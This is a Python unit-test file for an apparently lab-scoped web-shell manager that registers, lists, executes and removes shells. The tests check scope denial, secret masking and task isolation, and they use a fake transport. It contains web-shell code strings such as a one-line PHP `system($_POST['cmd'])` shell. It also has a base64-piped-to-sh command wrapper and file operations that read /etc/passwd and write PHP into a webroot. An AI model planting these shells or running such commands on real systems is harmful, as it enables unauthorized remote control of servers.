"""Unit tests for the controlled WebShell manager (``webshell_tools``).

All tests are hermetic: the default ``http_send`` transport is patched to raise if
used, and every handler that talks to a shell receives an injected fake sender.
"""

from __future__ import annotations

import base64
import json
from pathlib import Path
import tempfile
import unittest
import urllib.parse
from unittest import mock

from xterfusion.execution import webshell_tools as wt
from xterfusion.models import ActionProposal, ScopePolicy
from xterfusion.storage.db import StateStore


IN_SCOPE_URL = "http://shell.lab.local:8080/upload/shell.php"
PASSWORD = "S3cr3tPassw0rd!"
EXPECTED_COLUMNS = {
    "shell_id",
    "task_id",
    "url",
    "shell_type",
    "method",
    "cmd_param",
    "password",
    "extra_params_json",
    "headers_json",
    "status",
    "os_info",
    "last_used_at",
    "created_by",
    "created_at",
    "updated_at",
}


class _FakeSender:
    """Injected transport: scripted responses, recorded calls, no sockets."""

    def __init__(self, responses=None):
        self.responses = list(responses or [])
        self.calls: list[dict] = []

    def __call__(self, method, url, headers, data, timeout):
        body = ""
        if data is not None:
            body = data.decode("utf-8") if isinstance(data, bytes) else str(data)
        self.calls.append(
            {
                "method": method,
                "url": url,
                "headers": dict(headers),
                "body": body,
                "timeout": timeout,
            }
        )
        if not self.responses:
            raise AssertionError("unexpected transport call")
        item = self.responses.pop(0)
        if isinstance(item, BaseException):
            raise item
        return item

    def form(self, index: int = 0) -> dict[str, list[str]]:
        return urllib.parse.parse_qs(self.calls[index]["body"])


class WebShellToolsTestCase(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="xf_webshell_")
        self.store = StateStore(Path(self._tmp.name) / "state.sqlite")
        self.scope = ScopePolicy(
            allowed_domains=["lab.local"], allowed_ports=[8080]
        )
        self._real_http_send = wt.http_send
        patcher = mock.patch.object(
            wt,
            "http_send",
            side_effect=AssertionError("the default network transport must not be used"),
        )
        patcher.start()
        self.addCleanup(patcher.stop)

    def tearDown(self) -> None:
        self.store.close()
        self._tmp.cleanup()

    # -- helpers ------------------------------------------------------------

    def _proposal(
        self,
        tool_name: str,
        params: dict,
        *,
        task_id: str = "task_ws_1",
        target: str = IN_SCOPE_URL,
    ) -> ActionProposal:
        return ActionProposal(
            task_id=task_id,
            intent_id="intent_ws",
            worker_id="worker_ws",
            tool_name=tool_name,
            target=target,
            params=params,
            rationale="Authorized WebShell management on isolated lab target",
            estimated_impact="medium",
            idempotency_key=f"ws-{tool_name}-{task_id}-{len(params)}",
            timeout_sec=5.0,
        )

    def _add(
        self,
        *,
        url: str = IN_SCOPE_URL,
        password: str = PASSWORD,
        headers: dict | None = None,
        extra_params: dict | None = None,
        shell_type: str = "php",
        task_id: str = "task_ws_1",
        sender=None,
    ) -> dict:
        if headers is None:
            headers = {"X-Trace": "trace-ok"}
        code, out, err = wt.run_webshell_add(
            self._proposal(
                "webshell_add",
                {
                    "url": url,
                    "shell_type": shell_type,
                    "password": password,
                    "headers": headers,
                    "extra_params": extra_params or {},
                },
                task_id=task_id,
                target=url,
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, f"{out} {err}")
        return json.loads(out)

    def _rows(self) -> list[dict]:
        wt.ensure_webshell_schema(self.store)
        return self.store.fetchall("SELECT * FROM webshells ORDER BY created_at")

    # -- schema -------------------------------------------------------------

    def test_tool_names_constant(self) -> None:
        self.assertEqual(
            wt.WEBSHELL_TOOL_NAMES,
            frozenset(
                {
                    "webshell_add",
                    "webshell_list",
                    "webshell_exec",
                    "webshell_file",
                    "webshell_remove",
                }
            ),
        )

    def test_ensure_schema_idempotent_and_exact_shape(self) -> None:
        wt.ensure_webshell_schema(self.store)
        wt.ensure_webshell_schema(self.store)  # second call must be a no-op
        columns = {
            row["name"]: row
            for row in self.store.fetchall("PRAGMA table_info(webshells)")
        }
        self.assertEqual(set(columns), EXPECTED_COLUMNS)
        self.assertEqual(columns["shell_id"]["pk"], 1)
        self.assertEqual(columns["method"]["dflt_value"], "'post'")
        self.assertEqual(columns["cmd_param"]["dflt_value"], "'cmd'")
        self.assertEqual(columns["password"]["dflt_value"], "''")
        self.assertEqual(columns["extra_params_json"]["dflt_value"], "'{}'")
        self.assertEqual(columns["headers_json"]["dflt_value"], "'{}'")
        self.assertEqual(columns["status"]["dflt_value"], "'active'")
        self.assertEqual(columns["os_info"]["dflt_value"], "''")
        self.assertEqual(columns["last_used_at"]["dflt_value"], "''")
        self.assertEqual(columns["created_by"]["dflt_value"], "''")

        # Re-running the DDL must preserve existing rows.
        self._add()
        self.assertEqual(len(self._rows()), 1)
        wt.ensure_webshell_schema(self.store)
        self.assertEqual(len(self._rows()), 1)

    # -- add / list ---------------------------------------------------------

    def test_add_persists_fields_and_masks_password(self) -> None:
        headers = {"X-Trace": "trace-ok"}
        extra = {"tag": "shell"}
        result = self._add(headers=headers, extra_params=extra)
        self.assertTrue(result["ok"])
        self.assertTrue(result["shell_id"].startswith("ws_"))
        self.assertEqual(result["task_id"], "task_ws_1")
        self.assertEqual(result["shell_type"], "php")
        self.assertEqual(result["method"], "post")
        self.assertEqual(result["cmd_param"], "cmd")
        self.assertEqual(result["status"], "active")
        self.assertFalse(result["credential_test"])
        self.assertTrue(result["scope_checked"])
        self.assertEqual(result["password"], wt.mask_secret(PASSWORD))
        self.assertNotIn(PASSWORD, json.dumps(result))
        row = self._rows()[0]
        self.assertEqual(row["password"], PASSWORD)  # DB stores the secret as-is
        self.assertEqual(row["task_id"], "task_ws_1")
        self.assertEqual(row["created_by"], "worker_ws")
        self.assertEqual(json.loads(row["headers_json"]), headers)
        self.assertEqual(json.loads(row["extra_params_json"]), extra)
        self.assertEqual(row["last_used_at"], "")

    def test_add_never_probes_the_shell(self) -> None:
        def exploding_sender(*_args, **_kwargs):
            raise AssertionError("webshell_add must never contact the shell")

        result = self._add(sender=exploding_sender)
        self.assertTrue(result["ok"])
        self.assertFalse(result["credential_test"])

    def test_add_rejects_invalid_inputs(self) -> None:
        cases = [
            ({"shell_type": "php"}, 2),  # missing url
            ({"url": "ftp://shell.lab.local:8080/x.php"}, 2),
            ({"url": "http://"}, 2),
            ({"url": IN_SCOPE_URL, "shell_type": "python"}, 2),
            ({"url": IN_SCOPE_URL, "method": "put"}, 2),
            ({"url": IN_SCOPE_URL, "cmd_param": "bad param!"}, 2),
        ]
        for params, expected_code in cases:
            with self.subTest(params=params):
                code, out, err = wt.run_webshell_add(
                    self._proposal("webshell_add", params),
                    self.scope,
                    self.store,
                )
                self.assertEqual(code, expected_code, f"{out} {err}")
                self.assertFalse(json.loads(out)["ok"])
        self.assertEqual(len(self._rows()), 0)

    def test_add_scope_denial_returns_126_with_marker_and_no_row(self) -> None:
        out_of_scope = "http://attacker.example.com:8080/shell.php"
        code, out, err = wt.run_webshell_add(
            self._proposal(
                "webshell_add", {"url": out_of_scope}, target=out_of_scope
            ),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 126)
        payload = json.loads(out)
        self.assertFalse(payload["ok"])
        self.assertTrue(payload["scope_denied"])
        self.assertIn("scope_denied", out)
        self.assertIn("scope_denied", err)
        self.assertEqual(len(self._rows()), 0)

    def test_list_masks_password_headers_and_url_userinfo(self) -> None:
        url = "http://user:URLPW12345@shell.lab.local:8080/upload/shell.php?token=QTOKEN12345"
        headers = {
            "Authorization": "Bearer TOPSECRETTOKEN123",
            "Cookie": "sid=COOKIESECRET",
            "X-Trace": "trace-ok",
        }
        self._add(url=url, headers=headers, extra_params={"api_key": "APIKEY12345"})
        code, out, err = wt.run_webshell_list(
            self._proposal("webshell_list", {}), self.scope, self.store
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertEqual(payload["count"], 1)
        self.assertTrue(payload["secrets_masked"])
        item = payload["webshells"][0]
        for raw_secret in (
            PASSWORD,
            "URLPW12345",
            "QTOKEN12345",
            "TOPSECRETTOKEN123",
            "COOKIESECRET",
            "APIKEY12345",
        ):
            self.assertNotIn(raw_secret, out)
        self.assertNotIn("headers_json", item)
        self.assertNotIn("extra_params_json", item)
        self.assertEqual(item["headers"]["X-Trace"], "trace-ok")
        self.assertIn("__masked__:", json.dumps(item["headers"]))
        self.assertIn("***", item["url"])
        self.assertFalse(item["url"].count("URLPW12345"))
        self.assertEqual(item["extra_params"]["api_key"], wt.mask_secret("APIKEY12345"))

    def test_list_task_isolation_and_all_flag(self) -> None:
        self._add()
        self._add(url="http://shell.lab.local:8080/other.php", task_id="task_ws_2")
        code, out, err = wt.run_webshell_list(
            self._proposal("webshell_list", {}), self.scope, self.store
        )
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["count"], 1)

        code, out, err = wt.run_webshell_list(
            self._proposal("webshell_list", {"all": "true"}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertEqual(payload["count"], 2)
        self.assertTrue(payload["all_tasks"])

    # -- exec ---------------------------------------------------------------

    def test_exec_php_form_roundtrip_and_last_used_touch(self) -> None:
        shell = self._add(extra_params={"tag": "shell"})
        sender = _FakeSender([(200, "uid=0(root)\ngid=0(root)")])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec",
                {"shell_id": shell["shell_id"], "command": "id"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertTrue(payload["ok"])
        self.assertEqual(payload["output"], "uid=0(root)\ngid=0(root)")
        self.assertEqual(payload["status_code"], 200)
        self.assertFalse(payload["truncated"])
        self.assertEqual(len(sender.calls), 1)
        call = sender.calls[0]
        self.assertEqual(call["method"], "POST")
        self.assertEqual(call["url"], IN_SCOPE_URL)
        self.assertIn("x-www-form-urlencoded", call["headers"]["Content-Type"])
        self.assertEqual(call["headers"]["X-Trace"], "trace-ok")
        form = sender.form()
        self.assertEqual(form["cmd"], ["id"])
        self.assertEqual(form["password"], [PASSWORD])
        self.assertEqual(form["tag"], ["shell"])
        row = self.store.fetchone(
            "SELECT last_used_at FROM webshells WHERE shell_id = ?",
            (shell["shell_id"],),
        )
        self.assertTrue(row["last_used_at"])
        self.assertEqual(payload["last_used_at"], row["last_used_at"])

    def test_exec_base64_wrapper(self) -> None:
        shell = self._add()
        sender = _FakeSender([(200, "root")])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec",
                {"shell_id": shell["shell_id"], "command": "id", "base64": True},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        payload = sender.form()["cmd"][0]
        self.assertTrue(payload.startswith("printf %s "))
        self.assertIn("| base64 -d | sh", payload)
        encoded = payload.split("printf %s ", 1)[1].split(" | base64", 1)[0]
        self.assertEqual(base64.b64decode(encoded).decode("utf-8"), "id")

    def test_exec_basic_auth_uses_password_not_form_param(self) -> None:
        shell = self._add(extra_params={"auth": "basic", "username": "admin"})
        sender = _FakeSender([(200, "root")])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec", {"shell_id": shell["shell_id"], "command": "id"}
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        expected = "Basic " + base64.b64encode(
            f"admin:{PASSWORD}".encode("utf-8")
        ).decode("ascii")
        self.assertEqual(sender.calls[0]["headers"]["Authorization"], expected)
        form = sender.form()
        self.assertNotIn("password", form)
        self.assertNotIn("auth", form)
        self.assertNotIn("username", form)

    def test_exec_scope_recheck_denied(self) -> None:
        shell = self._add()
        sender = _FakeSender([(200, "id")])
        narrow_scope = ScopePolicy(
            allowed_hosts=["other.lab.local"], allowed_ports=[8080]
        )
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec", {"shell_id": shell["shell_id"], "command": "id"}
            ),
            narrow_scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 126)
        self.assertIn("scope_denied", out)
        self.assertIn("scope_denied", err)
        self.assertEqual(sender.calls, [])
        row = self.store.fetchone(
            "SELECT last_used_at FROM webshells WHERE shell_id = ?",
            (shell["shell_id"],),
        )
        self.assertEqual(row["last_used_at"], "")

    def test_exec_task_mismatch_denied_then_allow_cross_task(self) -> None:
        shell = self._add(task_id="task_ws_other")
        sender = _FakeSender([(200, "root")])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec", {"shell_id": shell["shell_id"], "command": "id"}
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 126)
        payload = json.loads(out)
        self.assertTrue(payload["task_mismatch"])
        self.assertIn("task_mismatch", err)
        self.assertEqual(sender.calls, [])

        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec",
                {
                    "shell_id": shell["shell_id"],
                    "command": "id",
                    "allow_cross_task": True,
                },
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["output"], "root")

    def test_exec_missing_and_not_found(self) -> None:
        code, out, _err = wt.run_webshell_exec(
            self._proposal("webshell_exec", {"shell_id": "ws_missing", "command": "id"}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 2)
        self.assertIn("webshell_not_found", json.loads(out)["error"])

        code, out, _err = wt.run_webshell_exec(
            self._proposal("webshell_exec", {"shell_id": "ws_missing"}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 2)
        self.assertFalse(json.loads(out)["ok"])

    def test_exec_error_redacts_stored_secret(self) -> None:
        shell = self._add()
        sender = _FakeSender(
            [RuntimeError(f"rejected credentials {PASSWORD} for admin")]
        )
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec", {"shell_id": shell["shell_id"], "command": "id"}
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 1)
        self.assertFalse(json.loads(out)["ok"])
        self.assertNotIn(PASSWORD, out)
        self.assertNotIn(PASSWORD, err)
        self.assertIn("transport_error", out)

    def test_exec_caps_oversized_response(self) -> None:
        shell = self._add()
        huge = "A" * (wt.MAX_RESPONSE_BYTES + 5000)
        sender = _FakeSender([(200, huge)])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec", {"shell_id": shell["shell_id"], "command": "cat x"}
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertTrue(payload["truncated"])
        self.assertLessEqual(
            len(payload["output"]),
            wt.MAX_RESPONSE_BYTES + len(wt.TRUNCATION_MARKER),
        )
        self.assertTrue(payload["output"].endswith(wt.TRUNCATION_MARKER))

    # -- file operations ----------------------------------------------------

    def test_file_list_read_write_roundtrip(self) -> None:
        shell = self._add()
        sender = _FakeSender(
            [
                (200, "total 0\n-rw-r--r-- 1 www www 5 a.txt"),
                (200, "flag{from_webshell}"),
                (200, wt.WRITE_OK_MARKER),
            ]
        )
        shell_id = shell["shell_id"]

        code, out, err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {"shell_id": shell_id, "operation": "list", "path": "/var/www/html"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        listing = json.loads(out)
        self.assertEqual(listing["operation"], "list")
        self.assertIn("a.txt", listing["output"])
        self.assertIn("ls -la", sender.form()["cmd"][0])
        self.assertIn("/var/www/html", sender.form()["cmd"][0])

        code, out, err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {"shell_id": shell_id, "operation": "read", "path": "/etc/passwd"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        read_payload = json.loads(out)
        self.assertEqual(read_payload["output"], "flag{from_webshell}")
        self.assertIn("cat ", sender.form(1)["cmd"][0])
        self.assertIn("/etc/passwd", sender.form(1)["cmd"][0])

        content = "<?php echo 'x'; ?>"
        code, out, err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {
                    "shell_id": shell_id,
                    "operation": "write",
                    "path": "/var/www/html/x.php",
                    "content": content,
                },
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        write_payload = json.loads(out)
        self.assertEqual(write_payload["operation"], "write")
        self.assertEqual(write_payload["bytes_written"], len(content.encode("utf-8")))
        self.assertTrue(write_payload["confirmed"])
        write_cmd = sender.form(2)["cmd"][0]
        self.assertIn("base64 -d > /var/www/html/x.php", write_cmd)
        self.assertIn(wt.WRITE_OK_MARKER, write_cmd)

        row = self.store.fetchone(
            "SELECT last_used_at FROM webshells WHERE shell_id = ?", (shell_id,)
        )
        self.assertTrue(row["last_used_at"])

    def test_file_write_too_large_rejected(self) -> None:
        shell = self._add()
        sender = _FakeSender([])
        code, out, _err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {
                    "shell_id": shell["shell_id"],
                    "operation": "write",
                    "path": "/tmp/big.bin",
                    "content": "A" * (wt.MAX_FILE_WRITE_BYTES + 1),
                },
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 1)
        self.assertIn("content_too_large", json.loads(out)["error"])
        self.assertEqual(sender.calls, [])

    def test_file_invalid_requests_and_task_mismatch(self) -> None:
        shell = self._add(task_id="task_ws_other")
        sender = _FakeSender([])
        code, out, _err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {"shell_id": shell["shell_id"], "operation": "delete", "path": "/tmp"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 2)
        self.assertFalse(json.loads(out)["ok"])

        code, out, err = wt.run_webshell_file(
            self._proposal(
                "webshell_file",
                {"shell_id": shell["shell_id"], "operation": "list", "path": "/"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 126)
        self.assertIn("task_mismatch", err)
        self.assertEqual(sender.calls, [])

    # -- remove -------------------------------------------------------------

    def test_remove_is_idempotent_and_purge_cleans_task(self) -> None:
        first = self._add()
        shell_id = first["shell_id"]
        code, out, err = wt.run_webshell_remove(
            self._proposal("webshell_remove", {"shell_id": shell_id}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertTrue(payload["removed"])
        self.assertEqual(payload["removed_count"], 1)
        self.assertIsNone(
            self.store.fetchone(
                "SELECT shell_id FROM webshells WHERE shell_id = ?", (shell_id,)
            )
        )

        code, out, err = wt.run_webshell_remove(
            self._proposal("webshell_remove", {"shell_id": shell_id}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertFalse(payload["removed"])
        self.assertTrue(payload["not_found"])

        self._add()
        self._add(url="http://shell.lab.local:8080/second.php")
        code, out, err = wt.run_webshell_remove(
            self._proposal("webshell_remove", {"purge": True}),
            self.scope,
            self.store,
        )
        self.assertEqual(code, 0, err)
        payload = json.loads(out)
        self.assertTrue(payload["purged"])
        self.assertEqual(payload["removed_count"], 2)
        self.assertEqual(len(self._rows()), 0)

        code, _out, _err = wt.run_webshell_remove(
            self._proposal("webshell_remove", {}), self.scope, self.store
        )
        self.assertEqual(code, 2)

    # -- payload helpers / http defaults ------------------------------------

    def test_build_shell_code_minimal(self) -> None:
        self.assertEqual(
            wt.build_shell_code("php"),
            "<?php system($_POST['cmd']); ?>",
        )
        self.assertIn('getParameter("cmd")', wt.build_shell_code("jsp"))
        self.assertIn("Request.Form", wt.build_shell_code("asp"))
        self.assertIn("Process.Start", wt.build_shell_code("aspx"))
        with self.assertRaises(ValueError):
            wt.build_shell_code("python")
        with self.assertRaises(ValueError):
            wt.build_shell_code("php", "bad param")

    def test_exec_output_redacts_stored_secret(self) -> None:
        shell = self._add()
        sender = _FakeSender([(200, f"leaked {PASSWORD} in output")])
        code, out, err = wt.run_webshell_exec(
            self._proposal(
                "webshell_exec",
                {"shell_id": shell["shell_id"], "command": "env"},
            ),
            self.scope,
            self.store,
            sender=sender,
        )
        self.assertEqual(code, 0, err)
        self.assertNotIn(PASSWORD, out)
        self.assertIn("***", json.loads(out)["output"])

    def test_handler_map_covers_all_tool_names(self) -> None:
        self.assertEqual(set(wt.WEBSHELL_HANDLERS), set(wt.WEBSHELL_TOOL_NAMES))
        for handler in wt.WEBSHELL_HANDLERS.values():
            self.assertTrue(callable(handler))

    def test_http_send_returns_error_tuple_without_raising(self) -> None:
        status, text = self._real_http_send("GET", "not a url", {}, None, 1.0)
        self.assertEqual(status, 0)
        self.assertIn("transport_error", text)

    def test_default_transport_refuses_redirects(self) -> None:
        handler = wt._NoRedirectHandler()
        self.assertIsNone(
            handler.redirect_request(
                None, None, 302, "Found", None, "http://attacker.example/"
            )
        )


if __name__ == "__main__":
    unittest.main()
